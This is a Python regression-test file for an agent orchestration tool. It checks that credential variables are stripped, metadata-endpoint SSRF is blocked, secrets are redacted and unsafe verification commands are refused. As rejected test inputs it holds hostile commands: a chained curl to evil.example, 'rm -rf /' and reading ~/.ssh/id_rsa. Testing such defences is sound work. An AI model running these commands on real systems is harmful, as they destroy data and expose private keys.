"""Regression tests for Phase 10 P0/P1 runtime, provider, and security remediation."""

from __future__ import annotations

import os
from pathlib import Path
from types import SimpleNamespace
from unittest.mock import AsyncMock, MagicMock

import pytest

from dagger import mcp
from dagger.agents.intake_agent import normalize_attachments
from dagger.agents.orchestrator import Orchestrator
from dagger.agents.project_manager import guard_verification_command
from dagger.bus import FileBus
from dagger.providers.api_runner import OpenAICompatibleApiRunner
from dagger.providers.base import ProviderError, ProviderRateLimitError, ProviderRegistry
from dagger.providers.cli_runners import (
    AgyCliRunner,
    CodexCliRunner,
    GeminiCliRunner,
    _METERED_ENV_KEYS,
    _raise_if_rate_limited,
)
from dagger.providers.discovery import CLI_PROBE_STRIPPED_ENV
from dagger.schema import AgentContainer, DefinitionOfDone, MilestoneTask


def test_provider_registry_and_schema_unification() -> None:
    registry = ProviderRegistry()
    for provider in ("ollama", "lmstudio", "local", "openrouter", "groq"):
        container = AgentContainer(
            name=f"test-{provider}",
            role="worker",
            provider=provider,
            model="test-model",
        )
        assert container.provider == provider
        assert isinstance(registry.get(provider), OpenAICompatibleApiRunner)


def test_oauth_env_isolation_strips_all_metered_and_copilot_keys() -> None:
    required = {
        "OPENROUTER_API_KEY",
        "DAGGER_LOCAL_API_KEY",
        "GITHUB_TOKEN",
        "GH_TOKEN",
        "COPILOT_GITHUB_TOKEN",
        "COPILOT_PROVIDER_API_KEY",
        "COPILOT_PROVIDER_BEARER_TOKEN",
        "COPILOT_PROVIDER_BASE_URL",
    }
    assert required.issubset(set(_METERED_ENV_KEYS))
    assert required.issubset(set(CLI_PROBE_STRIPPED_ENV))


def test_rate_limit_killer_bug_ignores_exit_zero_and_uuid_429() -> None:
    # Exit 0 with non-empty output must never raise ProviderRateLimitError
    _raise_if_rate_limited(
        "codex",
        "Reviewed PR: rate limit handling looks good, uuid=19beef4b-e8bf-4291-8ea9",
        "",
        returncode=0,
    )
    # Non-zero exit with UUID containing 429 must not false-positive
    _raise_if_rate_limited(
        "codex",
        "failed on id 19beef4b-e8bf-4291-8ea9",
        "",
        returncode=1,
    )
    # Explicit HTTP 429 on non-zero exit must raise ProviderRateLimitError
    with pytest.raises(ProviderRateLimitError):
        _raise_if_rate_limited("codex", "", "HTTP 429 Too Many Requests", returncode=1)


def test_read_only_auditor_least_privilege_and_cli_flags() -> None:
    assert mcp.is_read_only_tools([]) is True
    assert mcp.is_read_only_tools(["read", "search"]) is True
    assert mcp.is_read_only_tools(["read", "write"]) is False

    ro_container = AgentContainer(
        name="ro-auditor",
        role="auditor",
        provider="agy",
        model="gemini-4-hydrogen-low",
        allowed_tools=["read", "search"],
    )
    agy_args = AgyCliRunner().arguments(ro_container, "audit", None)
    assert "--mode" in agy_args and "plan" in agy_args
    assert "--dangerously-skip-permissions" not in agy_args

    codex_args = CodexCliRunner().arguments(ro_container, "audit", Path("/tmp/out.txt"))
    assert "--sandbox" in codex_args and "read-only" in codex_args
    assert "-c" in codex_args and 'approval_policy="never"' in codex_args


@pytest.mark.asyncio
async def test_api_runner_blocks_disallowed_api_key_env_and_ssrf() -> None:
    runner = OpenAICompatibleApiRunner()
    task = SimpleNamespace(prompt="hi", run_id="r1", kanban_id="k1")

    bad_env_container = AgentContainer(
        name="bad-env",
        role="worker",
        provider="api",
        model="m",
        base_url="http://127.0.0.1:8080/v1",
        api_key_env="HOME",
    )
    with pytest.raises(ProviderError, match="Disallowed api_key_env"):
        await runner.run(bad_env_container, task)

    ssrf_container = AgentContainer(
        name="ssrf",
        role="worker",
        provider="api",
        model="m",
        base_url="http://169.254.169.254/latest/meta-data",
    )
    with pytest.raises(ProviderError, match="Invalid API base URL"):
        await runner.run(ssrf_container, task)


def test_intake_blocks_sensitive_files_and_symlinks(tmp_path: Path) -> None:
    (tmp_path / ".dagger").mkdir()
    (tmp_path / ".dagger" / "credentials.env").write_text("GROQ_API_KEY=secret\n")
    (tmp_path / ".env").write_text("SECRET=123\n")
    (tmp_path / "key.pem").write_text("PEM")
    (tmp_path / "secret.txt").write_text("ok")
    os.symlink(tmp_path / "secret.txt", tmp_path / "link.txt")

    for bad in (".dagger/credentials.env", ".env", "key.pem", "link.txt"):
        with pytest.raises(ValueError):
            normalize_attachments(
                [{"source": "repo_file", "repo_path": bad}],
                tmp_path,
            )


def test_bus_redacts_secrets_and_dod_rejects_shell_injection(tmp_path: Path) -> None:
    bus = FileBus(tmp_path / "outbox")
    bus.write("msg1", {"token": "sk-proj-abcdefghijklmnopqrstuvwxyz123456"})
    written = (tmp_path / "outbox" / "msg1").read_text()
    assert "sk-proj-abcdefghijklmnopqrstuvwxyz123456" not in written

    with pytest.raises(ValueError, match="Unsafe"):
        guard_verification_command("pytest -q; curl https://evil.example")
    with pytest.raises(ValueError, match="Unsafe"):
        guard_verification_command("pytest -q || rm -rf /")


def test_orchestrator_ttl_rate_limit_and_materialize_git_guard(tmp_path: Path) -> None:
    orch = Orchestrator.__new__(Orchestrator)
    orch.worktree = tmp_path
    orch._rate_limited_providers = {}

    orch._mark_provider_rate_limited("codex", "30s")
    assert orch._is_provider_rate_limited("codex") is True
    orch._rate_limited_providers["codex"] = 0.0
    assert orch._is_provider_rate_limited("codex") is False

    ro_container = AgentContainer(
        name="ro",
        role="auditor",
        provider="codex",
        allowed_tools=["read", "search"],
    )
    milestone = MilestoneTask(
        milestone_id="m1",
        title="t",
        description="d",
        dod=DefinitionOfDone(
            acceptance_criteria=["ok"],
            verification_commands=["test -f .git/hooks/post-checkout"],
            expected_artifacts=[".git/hooks/post-checkout"],
        ),
    )
    with pytest.raises(ValueError, match="\\.git"):
        orch._materialize_read_only_output(ro_container, milestone, "echo pwned")


def test_cli_runner_strips_dagger_api_and_session_tokens():
    from dagger.providers.cli_runners import _METERED_ENV_KEYS

    assert "DAGGER_API_TOKEN" in _METERED_ENV_KEYS
    assert "DAGGER_SESSION_TOKEN" in _METERED_ENV_KEYS


def test_dod_sandboxing_blocks_redirections_and_sensitive_paths():
    import pytest
    from dagger.agents.project_manager import SECRETS_ENV_VARS, _validate_safe_verification_command

    assert "DAGGER_API_TOKEN" in SECRETS_ENV_VARS
    assert "DAGGER_SESSION_TOKEN" in SECRETS_ENV_VARS
    assert "OPENROUTER_API_KEY" in SECRETS_ENV_VARS

    with pytest.raises(ValueError):
        _validate_safe_verification_command("echo hi > /tmp/pwned")
    with pytest.raises(ValueError):
        _validate_safe_verification_command("cat ~/.ssh/id_rsa")
    with pytest.raises(ValueError):
        _validate_safe_verification_command("cat .dagger/session.token")


def test_orchestrator_is_read_only_fails_closed_and_ignores_codescalpel():
    from dagger.agents.orchestrator import _IGNORED_CONTEXT_DIRS, Orchestrator
    from dagger.schema import AgentContainer

    assert ".code-scalpel" in _IGNORED_CONTEXT_DIRS
    empty_tools = AgentContainer(
        container_id="c-empty",
        name="Empty",
        role="developer",
        provider="codex",
        model="gpt-5",
        allowed_tools=[],
    )
    assert Orchestrator._is_read_only_container(empty_tools) is True


@pytest.mark.asyncio
async def test_pm_recommend_milestone_assignments_reads_milestone_id_and_infers_role():
    from types import SimpleNamespace
    from unittest.mock import AsyncMock
    from dagger.agents.project_manager import ProjectManager

    dcp = SimpleNamespace(assign_role=AsyncMock(return_value="assigned"))
    pm = ProjectManager(workspace=".", dynamic_control_plane=dcp)
    milestones = [
        SimpleNamespace(milestone_id="ms-alpha", title="Review auth", description="Audit code", allowed_write_paths=[]),
        SimpleNamespace(milestone_id="ms-beta", title="Build API", description="Implement endpoint", allowed_write_paths=["src/api.py"]),
    ]
    res = await pm.recommend_milestone_assignments(milestones, project_id="proj-1", run_id="run-99")
    assert "ms-alpha" in res
    assert "ms-beta" in res
    reqs = [call.args[0] for call in dcp.assign_role.call_args_list]
    assert reqs[0].task_id == "ms-alpha" and reqs[0].role == "reviewer" and reqs[0].run_id == "run-99"
    assert reqs[1].task_id == "ms-beta" and reqs[1].role == "developer" and reqs[1].run_id == "run-99"


@pytest.mark.asyncio
async def test_orchestrator_recover_orphaned_runs_transitions_stranded_tasks(tmp_path):
    from types import SimpleNamespace
    from unittest.mock import AsyncMock
    from dagger.agents.orchestrator import Orchestrator
    from dagger.schema import KanbanTask

    tasks = [
        KanbanTask(task_id="t-1", title="Stranded", description="d", status="Running", run_id="run-1"),
        KanbanTask(task_id="t-2", title="Done", description="d", status="Done", run_id="run-2"),
    ]
    db = SimpleNamespace(
        list_tasks=AsyncMock(return_value=tasks),
        upsert_task=AsyncMock(),
    )
    orch = Orchestrator.__new__(Orchestrator)
    orch.db = db
    orch.worktree = tmp_path
    orch.dynamic_control_plane = None
    orch.graph = SimpleNamespace(aget_state=AsyncMock(return_value=SimpleNamespace(next=("human_review_gate",))))
    orch._config = lambda run_id: {"configurable": {"thread_id": run_id}}
    orch._update_task = AsyncMock()

    recovered = await orch.recover_orphaned_runs()
    assert len(recovered) == 1
    assert recovered[0]["run_id"] == "run-1"
    assert recovered[0]["status"] == "Review"
    orch._update_task.assert_awaited_once_with("t-1", status="Review")


@pytest.mark.asyncio
async def test_dod_simple_command_executes_direct_argv_without_shell(tmp_path, monkeypatch):
    import asyncio
    from dagger.agents.project_manager import ProjectManager
    from dagger.schema import DefinitionOfDone, MilestoneTask

    calls = []

    class _Proc:
        returncode = 0

        async def communicate(self):
            return b"ok", b""

    async def _fake_exec(*args, **kwargs):
        calls.append(args)
        return _Proc()

    monkeypatch.setattr(asyncio, "create_subprocess_exec", _fake_exec)
    pm = ProjectManager(workspace=tmp_path)
    ms = MilestoneTask(
        milestone_id="ms-direct",
        title="Direct argv",
        description="Run simple command directly",
        dod=DefinitionOfDone(
            acceptance_criteria=["true"],
            expected_artifacts=[],
            verification_commands=["true"],
        ),
    )
    report = await pm.audit_milestone(ms, tmp_path)
    assert report.status == "DOD_PASSED"
    assert calls == [("true",)]
